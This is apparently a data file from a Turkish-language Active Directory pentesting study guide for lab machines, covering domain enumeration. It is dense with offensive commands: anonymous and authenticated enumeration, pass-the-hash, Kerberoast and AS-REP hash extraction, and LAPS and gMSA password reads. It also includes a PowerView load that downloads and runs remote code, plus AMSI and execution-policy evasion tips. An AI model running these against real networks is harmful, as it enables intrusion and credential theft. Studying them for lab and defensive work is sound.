/* Section 2 — Domain Enumeration (Unauth + Auth) */
window.GW.push({
  id: "enum",
  num: 2,
  navTitle: "Domain Enumeration",
  title: "Domain Enumeration (Unauth + Auth)",
  stage: "enum",
  intro:
    "<p>Portları gördün ([[recon]]); şimdi domain'in <strong>iç haritasını</strong> çıkaracaksın: kullanıcılar, " +
    "gruplar, share'ler, parola politikası, ACL'ler ve saldırı yolları. İki mod var: <b>unauth/anonymous</b> " +
    "(null session, LDAP anonymous, RID brute) ile bir kullanıcı adı listesi/domain bilgisi topla; sonra elinde " +
    "<b>en az bir cred</b> olunca (<code>$USER:$PASS</code> ya da <code>$HASH</code>) <b>authenticated</b> enum'a geç " +
    "ve <code>nxc</code> + <b>BloodHound</b> ile tüm forest'ı grafiğe dök.</p>" +
    "<p>Altın kural: <strong>enum → BloodHound → shortest path</strong>. Elle kullanıcı saymak yerine BloodHound'un " +
    "\"kime saldırırsam DA olurum\" sorusunu cevaplamasına izin ver. Ama önce parola politikasını oku — " +
    "spray'den önce <b>lockout threshold</b> bilmezsen hesapları kilitlersin.</p>",
  callouts: [
    { kind: "tip", text: "**Sıra:** önce anonymous (enum4linux-ng + rpcclient + ldapsearch), bir user/cred bulunca hemen `nxc` ile doğrula, sonra `bloodhound-python -c All`. Grafik hazır olmadan spray/roast'a koşma — hedefini BloodHound seçsin." },
    { kind: "warn", text: "**Lockout refleksi:** Herhangi bir parola denemesinden ÖNCE `nxc smb $DC_IP -u '' -p '' --pass-pol` çalıştır. `Account Lockout Threshold` biliniyor olmalı; bilmiyorsan spray = hesap kilitleme = lab/sınav başarısızlığı. Detay [[preauth]]." },
    { kind: "tip", text: "**FQDN şart:** Kerberos ile (`-k`) enum yaparken IP değil `$DC_HOST` kullan ve `/etc/hosts` doğru olsun; aksi halde `KRB_AP_ERR_...` alırsın. Clock skew için `sudo ntpdate $DC_IP`." }
  ],
  tables: [
    {
      title: "Enum modu → hangi araç → ne verir",
      headers: ["Mod", "Araç", "Ne çeker", "Git →"],
      rows: [
        ["Anonymous SMB", "enum4linux-ng · rpcclient", "users, groups, pass-pol, RID brute, domain SID", "[[preauth]]"],
        ["Anonymous LDAP", "ldapsearch · ldapdomaindump", "naming context, tüm objeler, SPN, description parolaları", "[[kerberos]]"],
        ["Authenticated SMB", "nxc smb", "shares, sessions, loggedon, LAPS, RID brute", "[[dumping]]"],
        ["Authenticated LDAP", "nxc ldap · BloodHound", "gMSA, LAPS, delegation, ACL, trust", "[[acl]] · [[delegation]]"],
        ["Host içi (Windows)", "PowerView · AD Module", "InterestingACL, DomainTrust, GPO", "[[domainpriv]]"],
        ["Graph", "bloodhound-python · SharpHound", "shortest path to DA, Kerberoastable, DCSync", "[[fullchain]]"]
      ]
    }
  ],
  techniques: [
    {
      id: "smb-null",
      title: "Null / Anonymous SMB Enum",
      term: "null session · rpcclient · smbmap",
      when: "🎯 nmap'te 139/445 açık ([[recon]]) ve henüz cred yok. `nxc smb $IP` domain/host verdi, şimdi anonymous bağlantıyla user/group/policy sızdırmak istiyorsun.",
      prereq: "🧩 Hedefe 445 (veya 139) erişimi. Kimlik gerekmez — null/anonymous (\"\":\"\") session denenir. Bazı DC'ler RestrictAnonymous ile kapatır.",
      commands: [
        { label: "enum4linux-ng", code: "# hepsi-bir-arada anonymous enum (users, groups, shares, pass-pol, os)\nenum4linux-ng -A $IP\n# sadece user + pass-pol istersen\nenum4linux-ng -U -P $IP" },
        { label: "rpcclient", code: "# null session ile MSRPC\nrpcclient -U \"\" -N $IP\n# --- interaktif kabukta ($>) çalıştır: ---\n#   querydispinfo      # tüm kullanıcılar + description (parola sızabilir!)\n#   enumdomusers       # user listesi + RID\n#   enumdomgroups      # grup listesi\n#   getdompwinfo       # parola politikası (min uzunluk, complexity)\n#   lsaquery           # domain adı + domain SID (RID brute için şart)\n#   lookupnames administrator   # isim -> SID\n#   queryuser 0x1f4    # tek user detay (RID 500 = Administrator)" },
        { label: "smbclient", code: "# anonymous share listesi (-N = no password)\nsmbclient -N -L //$IP\n# bir share'e anonymous bağlan\nsmbclient -N //$IP/SYSVOL" },
        { label: "smbmap", code: "# anonymous share + izin (READ/WRITE) haritası\nsmbmap -H $IP -u '' -p ''\n# recursive dosya listesi (Groups.xml / cpassword avı)\nsmbmap -H $IP -u '' -p '' -R --depth 5" }
      ],
      output: "📤 `enumdomusers` çıktısında `user:[svc_sql] rid:[0x455]` gibi satırlar; `getdompwinfo`'da min pwd length + lockout; `lsaquery`'de `Domain Sid: S-1-5-21-...`. Bu SID RID brute ve [[dumping]] için altındır. `querydispinfo` description alanında bazen parola.",
      next: "🔗 Kullanıcı listesi çıktıysa → [[preauth]] (AS-REP roast + spray). Domain SID + writable share bulduysan → [[dumping]] · [[privesc]]. LDAP tarafını da tara → aşağıdaki **LDAP Anonymous**.",
      stuck: "❌ `NT_STATUS_ACCESS_DENIED` = anonymous kapalı, cred lazım. `STATUS_LOGON_FAILURE` = null bile reddediliyor; guest hesabı dene (`-U guest%`). enum4linux-ng boş dönüyorsa `rpcclient -U '' -N` elle dene — bazen enum4linux timeout olur ama rpcclient çalışır.",
      boxes: ["Active", "Forest", "Support", "Cascade", "Return"],
      deeper: "HackTricks → SMB · S1ckB0y1337 AD-Mindmap"
    },
    {
      id: "ldap-anon",
      title: "LDAP Anonymous Enum",
      term: "ldapsearch · ldapdomaindump · windapsearch",
      when: "🎯 389/636 veya 3268 açık ([[recon]]). Anonymous LDAP bind bazı DC'lerde açıktır → kimliksiz tüm domain objelerini (user, computer, SPN, description) çekebilirsin.",
      prereq: "🧩 389 (LDAP) veya 3268 (Global Catalog) erişimi. Naming context'i (`DC=corp,DC=local`) rootDSE'den öğren; anonymous bind DC ayarına bağlı.",
      commands: [
        { label: "ldapsearch", code: "# 1) naming context'i öğren (base query, bind gerekmez)\nldapsearch -x -H ldap://$DC_IP -s base namingContexts\n# 2) TÜM objeleri dök (anonymous)\nldapsearch -x -H ldap://$DC_IP -b \"DC=corp,DC=local\"\n# 3) sadece kullanıcı + description (parola avı)\nldapsearch -x -H ldap://$DC_IP -b \"DC=corp,DC=local\" \"(objectClass=user)\" sAMAccountName description" },
        { label: "ldapsearch", code: "# SPN'li hesapları bul (Kerberoast hedefleri) — cred varsa daha iyi, anon bazen çalışır\nldapsearch -x -H ldap://$DC_IP -b \"DC=corp,DC=local\" \\\n  \"(&(objectClass=user)(servicePrincipalName=*))\" sAMAccountName servicePrincipalName" },
        { label: "ldapdomaindump", code: "# anonymous ise cred'siz, değilse -u/-p ver; HTML+JSON+grep dump üretir\nldapdomaindump -u '' -p '' ldap://$DC_IP -o ldapdump/\n# authenticated\nldapdomaindump -u '$DOMAIN\\\\$USER' -p '$PASS' ldap://$DC_IP -o ldapdump/" },
        { label: "windapsearch", code: "# kullanıcıları çek\nwindapsearch -d $DOMAIN --dc-ip $DC_IP -U\n# bilgisayarları çek\nwindapsearch -d $DOMAIN --dc-ip $DC_IP -C\n# Kerberoastable / AS-REP roastable özel modüller\nwindapsearch -d $DOMAIN --dc-ip $DC_IP --custom \"(userAccountControl:1.2.840.113556.1.4.803:=4194304)\"" }
      ],
      output: "📤 rootDSE'den `defaultNamingContext: DC=corp,DC=local`. Tam dump'ta `sAMAccountName`, `userPrincipalName`, `servicePrincipalName`, `description`, `userAccountControl` (0x800000 → DONT_REQ_PREAUTH). ldapdomaindump → `domain_users.html`, `domain_computers.html`, `domain_users.grep`.",
      next: "🔗 SPN'li hesap gördün → [[kerberos]] (Kerberoast). `userAccountControl` DONT_REQ_PREAUTH → [[preauth]] (AS-REP). description'da parola → [[preauth]] spray. Cred varsa → aşağıdaki **NetExec**.",
      stuck: "❌ Anonymous bind kapalıysa `ldap_bind: Operation error` veya boş sonuç → cred lazım (`-D '$USER@$DOMAIN' -w '$PASS'`). `-b` yanlışsa `No such object`; önce base query ile naming context'i teyit et. 636 (LDAPS) sertifika hatası verirse `LDAPTLS_REQCERT=never` ile dene.",
      boxes: ["Forest", "Sauna", "Intelligence", "Timelapse", "Support"],
      deeper: "HackTricks → LDAP · ired.team → LDAP enum"
    },
    {
      id: "nxc-smb",
      title: "NetExec (nxc) — SMB Protokolü (Authenticated)",
      term: "netexec smb + tüm flag'ler",
      when: "🎯 Elinde en az bir geçerli cred var (`$USER:$PASS` veya `$HASH`). SMB üzerinden tek komutla user, share, session, policy, LAPS ve RID brute yapmak istiyorsun. Enum'un iş atı.",
      prereq: "🧩 445 açık + geçerli domain cred VEYA NTLM hash. Local admin gerektiren flag'ler (`--sam`, `--lsa`) için o hostta admin ol; enum flag'leri normal user ile çalışır.",
      commands: [
        { label: "nxc", code: "# 0) cred doğrula (Pwn3d! = local admin)\nnxc smb $DC_IP -u '$USER' -p '$PASS'\n# hash ile (Pass-the-Hash)\nnxc smb $DC_IP -u '$USER' -H '$HASH'\n# local hesap (domain değil)\nnxc smb $IP -u 'administrator' -H '$HASH' --local-auth" },
        { label: "nxc", code: "# --- domain envanteri (authenticated) ---\nnxc smb $DC_IP -u '$USER' -p '$PASS' --users          # domain kullanıcıları (badpwdcount dahil!)\nnxc smb $DC_IP -u '$USER' -p '$PASS' --groups         # domain grupları + üye sayısı\nnxc smb $DC_IP -u '$USER' -p '$PASS' --pass-pol       # parola politikası + LOCKOUT (spray öncesi ŞART)\nnxc smb $DC_IP -u '$USER' -p '$PASS' --rid-brute      # RID brute ile gizli userları çek (SID S-1-5-21..)" },
        { label: "nxc", code: "# --- host/share yüzeyi ---\nnxc smb $IP -u '$USER' -p '$PASS' --shares            # share'ler + READ/WRITE izni\nnxc smb $IP -u '$USER' -p '$PASS' --sessions          # aktif oturumlar (kim nerede)\nnxc smb $IP -u '$USER' -p '$PASS' --loggedon-users    # o an giriş yapmış kullanıcılar (avlanacak hedef)\nnxc smb $IP -u '$USER' -p '$PASS' --disks             # disk/paylaşım noktaları\nnxc smb $IP -u '$USER' -p '$PASS' --local-groups      # yerel gruplar (local admin kim?)" }
      ],
      output: "📤 `--users` her satırda `badpwdcount` ve `pwdLastSet` (spray güvenliği için kritik). `--shares` READ/WRITE kolonu; WRITE'lı share = dosya yerleştirme/coerce. `--rid-brute` anonymous göremediğin hesapları listeler. Cred geçerliyse başlıkta `[+]`, admin ise `(Pwn3d!)`.",
      next: "🔗 `--shares` READ → share'lerde parola/Groups.xml ara ([[privesc]]). `Pwn3d!` gördüğün host → [[dumping]] (secretsdump/sam). LDAP tarafı için → aşağıdaki **NetExec LDAP**. Grafik için → **BloodHound Collection**.",
      stuck: "❌ `STATUS_LOGON_FAILURE` = yanlış cred/domain; `-d $DOMAIN` ekle veya `--local-auth` dene. `STATUS_ACCOUNT_LOCKED_OUT` = spray'ledin, dur ([[preauth]] lockout). `STATUS_PASSWORD_EXPIRED` = cred geçerli ama parola değişmeli (`smbpasswd -r $DC_IP -U $USER`). Clock skew hatası → `sudo ntpdate $DC_IP`.",
      boxes: ["Blackfield", "Support", "Cascade", "Return", "Active", "Monteverde"],
      deeper: "NetExec Wiki → SMB protocol · HackTricks → CrackMapExec/NetExec"
    },
    {
      id: "nxc-ldap",
      title: "NetExec (nxc) — LDAP / gMSA / LAPS / Modüller",
      term: "netexec ldap + modules",
      when: "🎯 Cred'in var ve delegation, gMSA parolası, LAPS parolası, kimin nerede admin olduğu (whoami) gibi LDAP-tabanlı zenginlikleri toplamak istiyorsun. Kerberoast/AS-REP hedeflerini de nxc listeler.",
      prereq: "🧩 389/636 açık + geçerli cred. gMSA okuma yetkisi olan principal gerekir; LAPS için `ms-Mcs-AdmPwd` okuma ACL'i olan hesap gerekir (yoksa boş döner).",
      commands: [
        { label: "nxc", code: "# --- LDAP tabanlı toplama ---\nnxc ldap $DC_IP -u '$USER' -p '$PASS' --users               # LDAP'tan user (description dahil)\nnxc ldap $DC_IP -u '$USER' -p '$PASS' --kerberoasting kroast.txt   # SPN'li hesaplar -> TGS hash dosyaya\nnxc ldap $DC_IP -u '$USER' -p '$PASS' --asreproast asrep.txt       # preauth kapalı hesaplar -> AS-REP hash\nnxc ldap $DC_IP -u '$USER' -p '$PASS' --trusted-for-delegation     # unconstrained delegation hostları" },
        { label: "nxc", code: "# --- gizli sırlar: gMSA + LAPS ---\nnxc ldap $DC_IP -u '$USER' -p '$PASS' --gmsa            # gMSA managed password (okuma ACL'in varsa NTLM verir)\nnxc ldap $DC_IP -u '$USER' -p '$PASS' -M laps          # LAPS local admin parolaları (ms-Mcs-AdmPwd)\nnxc smb  $IP    -u '$USER' -p '$PASS' --laps           # LAPS ile bağlanıp SMB enum" },
        { label: "nxc", code: "# --- modüller (-L ile tüm modülleri listele) ---\nnxc ldap $DC_IP -u '$USER' -p '$PASS' -M whoami        # bu hesabın yetkileri/üyelikleri özeti\nnxc smb  $IP    -u '$USER' -p '$PASS' -M spider_plus    # tüm okunabilir share'leri tarayıp dosya ağacı JSON'a\nnxc ldap $DC_IP -u '$USER' -p '$PASS' -M adcs          # ADCS CA / sertifika şablonlarını listele\nnxc ldap $DC_IP -u '$USER' -p '$PASS' -M maq           # MachineAccountQuota (RBCD için önemli)" }
      ],
      output: "📤 `--kerberoasting` → dosyada `$krb5tgs$23$...` (hashcat **13100**). `--asreproast` → `$krb5asrep$23$...` (hashcat **18200**). `--gmsa` → `Account: svc_xxx NTLM: <hash>`. `-M laps` → `Computer:Password` çiftleri. `-M whoami` mevcut hesabın grup/hak özeti. `-M spider_plus` → `/tmp/nxc_hosted/...json`.",
      next: "🔗 Kerberoast/AS-REP hash → [[kerberos]] (crack). gMSA/LAPS NTLM → doğrudan [[dumping]] / evil-winrm. Unconstrained/MAQ → [[delegation]]. ADCS şablonu ilginçse → [[adcs]].",
      stuck: "❌ `--gmsa`/`-M laps` boş = okuma ACL'in yok (normal; ACL'i BloodHound'da ReadGMSAPassword/ReadLAPSPassword kenarından bul). `-M laps` çalışmıyorsa nxc güncelle (`pipx upgrade netexec`). `--kerberoasting` `KRB_AP_ERR_SKEW` verirse saat senkronize et.",
      boxes: ["Timelapse", "Monteverde", "Blackfield", "Support", "Flight"],
      deeper: "NetExec Wiki → LDAP · SpecterOps → gMSA/LAPS abuse"
    },
    {
      id: "bloodhound",
      title: "BloodHound Collection (Graph Enum)",
      term: "bloodhound-python · SharpHound · CE import",
      when: "🎯 Elinde en az bir cred var ve domain'in saldırı yollarını (shortest path to Domain Admins, Kerberoastable, DCSync, ACL zincirleri) elle değil grafik üzerinden görmek istiyorsun. Auth enum'un zirvesi.",
      prereq: "🧩 Geçerli domain cred (`$USER:$PASS` veya `-k` için TGT). Uzaktan (Linux) toplama için LDAP+SMB+DNS erişimi; SharpHound için hedef host içinde çalıştırma imkanı. CE için lokal neo4j.",
      commands: [
        { label: "bloodhound-python", code: "# uzaktan (Linux) tüm koleksiyon — cred ile\nbloodhound-python -u '$USER' -p '$PASS' -d '$DOMAIN' -ns $DC_IP -c All --zip\n# Kerberos (-k) ile toplama (parola yerine ticket; clock skew'e dikkat)\nexport KRB5CCNAME=$USER.ccache\nbloodhound-python -u '$USER' -k -d '$DOMAIN' -ns $DC_IP -c All --zip\n# DNS FQDN çözülmüyorsa hedefi FQDN ver + --dns-tcp\nbloodhound-python -u '$USER' -p '$PASS' -d '$DOMAIN' -ns $DC_IP -c All --dns-tcp --zip" },
        { label: "SharpHound", code: "# --- host içindeyseniz (Windows) ---\n# 1) PowerShell ingestor\nImport-Module .\\SharpHound.ps1\nInvoke-BloodHound -CollectionMethod All -Domain $DOMAIN -ZipFileName loot.zip\n# 2) exe ingestor (aynısı)\n.\\SharpHound.exe -c All -d $DOMAIN --zipfilename loot.zip\n# Session/loggedon için (bir süre bekleyip döngü)\n.\\SharpHound.exe -c All,Session,LoggedOn --loop --loopduration 00:10:00" },
        { label: "CE-import", code: "# --- BloodHound Community Edition (neo4j + web) ---\n# docker compose ile ayağa kaldır\ncurl -L https://ghst.ly/getbhce -o docker-compose.yml && docker compose up -d\n# tarayıcı: http://localhost:8080  (ilk şifre docker loglarında)\n# .zip'i UI'da: Administration -> File Ingest -> Upload File (zip'i sürükle)\n# LEGACY (v4.x): neo4j + BloodHound GUI ver açıp zip'i sürükleyerek import" }
      ],
      output: "📤 `.zip` içinde `*_users.json, *_computers.json, *_groups.json ...`. CE/legacy'ye import sonrası: **Shortest Path to Domain Admins**, **Kerberoastable Users**, **AS-REP Roastable**, **Find Principals with DCSync**, **Unconstrained Delegation** hazır sorguları. Node'a sağ tık → Node Info → Outbound ACL'ler.",
      next: "🔗 Kerberoastable → [[kerberos]]. Outbound ACL (GenericAll/WriteDacl/ForceChangePassword) → [[acl]]. Delegation kenarı → [[delegation]]. DCSync hakkı → [[dumping]]. Tam zincir kurgusu → [[fullchain]].",
      stuck: "❌ `bloodhound-python` DNS hatası (`Could not resolve`) → `-ns $DC_IP --dns-tcp` ve `/etc/hosts`. `-k` ile `Kerberos SessionError: KRB_AP_ERR_SKEW` → saat senkronize (`ntpdate $DC_IP`). CE zip'i eski sürümse import reddedebilir → ingestor ve CE sürümü uyumlu olmalı (SharpHound CE indir). Boş grafik → yanlış domain adı verdin.",
      boxes: ["Forest", "Blackfield", "Support", "Cascade", "Intelligence", "Escape"],
      deeper: "SpecterOps → BloodHound docs · The Hacker Recipes → BloodHound"
    },
    {
      id: "powerview",
      title: "PowerView / AD Module (Host İçi Enum)",
      term: "PowerView · ActiveDirectory module",
      when: "🎯 Bir domain-joined Windows host'ta shell'in var (assumed breach / RCE sonrası) ve Linux araçlarından bağımsız, doğrudan domain'i sorgulamak, ACL ve trust bulmak istiyorsun.",
      prereq: "🧩 Domain kullanıcı bağlamında çalışan bir shell (evil-winrm, RDP, C2). PowerView için `PowerView.ps1` yüklenebilmeli; AD module için RSAT (`ActiveDirectory` modülü) kurulu olmalı.",
      commands: [
        { label: "PowerShell", code: "# PowerView'i belleğe yükle (AMSI takılırsa isim değiştir / obfuscate)\nIEX(New-Object Net.WebClient).DownloadString('http://$LHOST/PowerView.ps1')\n# ya da lokal dosyadan\n. .\\PowerView.ps1" },
        { label: "PowerView", code: "# --- temel envanter ---\nGet-NetUser | select samaccountname,description,memberof\nGet-NetGroup 'Domain Admins' | select member\nGet-NetComputer | select name,operatingsystem,dnshostname\n# SPN'li hesaplar (Kerberoast hedefi)\nGet-NetUser -SPN | select samaccountname,serviceprincipalname" },
        { label: "PowerView", code: "# --- ACL & trust (saldırı yolu) ---\nGet-ObjectAcl -Identity '$USER' -ResolveGUIDs\n# domain genelinde ilginç/abuse edilebilir ACL'ler\nFind-InterestingDomainAcl -ResolveGUIDs | ? { $_.IdentityReferenceName -eq '$USER' }\n# domain trust'ları (lateral / cross-domain)\nGet-DomainTrust\nGet-NetGPOGroup    # GPO ile verilen local admin" },
        { label: "PowerShell", code: "# --- yerleşik AD Module (RSAT) — AMSI/AV daha az takar ---\nGet-ADUser -Filter * -Properties * | select samaccountname,description\nGet-ADComputer -Filter * -Properties operatingsystem | select name,operatingsystem\nGet-ADGroupMember 'Domain Admins'\n# preauth kapalı (AS-REP) hesaplar\nGet-ADUser -Filter {DoesNotRequirePreAuth -eq $true} -Properties DoesNotRequirePreAuth" }
      ],
      output: "📤 `Get-NetUser` description'larda gömülü parola; `Get-NetUser -SPN` Kerberoast adayları; `Find-InterestingDomainAcl` senin hesabının GenericAll/WriteDacl gibi hakları olan objeleri; `Get-DomainTrust` `TrustDirection`/`TrustType`. AD Module çıktısı aynı bilgiyi RSAT ile verir.",
      next: "🔗 SPN'li hesap → [[kerberos]]. Interesting ACL → [[acl]]. Trust bulundu → [[domainpriv]] / [[pivoting]]. Bulguları BloodHound ile teyit → **BloodHound Collection**.",
      stuck: "❌ PowerView yüklerken `IEX` engelli/AMSI patlıyor → AMSI bypass ([[privesc]]) veya SharpHound CE / SharpView kullan. AD Module yok (`Get-ADUser` bulunamadı) → RSAT kurulu değil; PowerView'e dön. `Get-ObjectAcl` yavaşsa `-ResolveGUIDs`'i sona bırak. Execution policy → `powershell -ep bypass`.",
      boxes: ["Active", "Cascade", "Return", "Blackfield", "Forest"],
      deeper: "HarmJ0y → PowerView cheatsheet · ired.team → AD enum"
    },
    {
      id: "pass-pol",
      title: "Parola Politikası + Lockout Kontrolü (Spray Öncesi Refleks)",
      term: "password policy · lockout threshold",
      when: "🎯 Bir kullanıcı listen var ve parola spray ([[preauth]]) yapmayı düşünüyorsun. HERHANGİ bir denemeden önce lockout threshold'u öğrenmezsen hesapları kilitlersin. Bu bir zorunlu duraktır.",
      prereq: "🧩 Anonymous SMB/RPC erişimi (cred'siz de çoğu zaman okunur) VEYA geçerli bir cred. Fine-Grained Password Policy (FGPP/PSO) varsa domain politikasından farklı olabilir.",
      commands: [
        { label: "nxc", code: "# authenticated (en net) — Lockout Threshold + Observation Window ver\nnxc smb $DC_IP -u '$USER' -p '$PASS' --pass-pol\n# anonymous dene (cred yoksa)\nnxc smb $DC_IP -u '' -p '' --pass-pol" },
        { label: "rpcclient", code: "# null session ile parola politikası\nrpcclient -U \"\" -N $DC_IP -c \"getdompwinfo\"\n# çıktı: min_password_length, password_properties (complexity)\n# lockout için elle:\nrpcclient -U \"\" -N $DC_IP -c \"getusrdompwinfo 0x1f4\"" },
        { label: "Windows", code: "# host içindeyseniz yerleşik komut\nnet accounts /domain\n# Fine-Grained (PSO) politikaları — bazı hesaplara ayrı kural\nGet-ADFineGrainedPasswordPolicy -Filter *\nGet-ADDefaultDomainPasswordPolicy" },
        { label: "ldapsearch", code: "# LDAP'tan lockout/observation değerleri (anonymous çalışabilir)\nldapsearch -x -H ldap://$DC_IP -b \"DC=corp,DC=local\" -s base \\\n  lockoutThreshold lockoutDuration minPwdLength pwdProperties" }
      ],
      output: "📤 `Account Lockout Threshold: 5` (5 yanlış → kilit; `0` = kilit yok, güvenle spray). `Reset Account Lockout Counter After: 30 minutes` (observation window — bu süre kadar bekleyip tekrar dene). `Minimum password length` → spray parolası kurgusu. `pwdProperties` bit'i complexity gerekli mi söyler.",
      next: "🔗 Threshold biliniyor → [[preauth]] (güvenli spray: threshold-1 deneme, sonra observation window kadar bekle). Threshold `0` → serbest spray. FGPP farklıysa hedef gruba dikkat.",
      stuck: "❌ `--pass-pol` boş/erişim yok → anonymous kapalı; en az bir cred gerekir. Domain politikası ile gerçek kilit uyuşmuyorsa muhtemelen **PSO/FGPP** var (`Get-ADFineGrainedPasswordPolicy`). Threshold'u öğrenemiyorsan **çok muhafazakar** ol: hesap başına saatte 1 deneme, tek parola, geniş user seti.",
      boxes: ["Sauna", "Support", "Blackfield", "Cascade", "Active"],
      deeper: "HackTricks → Password Spraying · The Hacker Recipes → Password policy"
    }
  ]
});
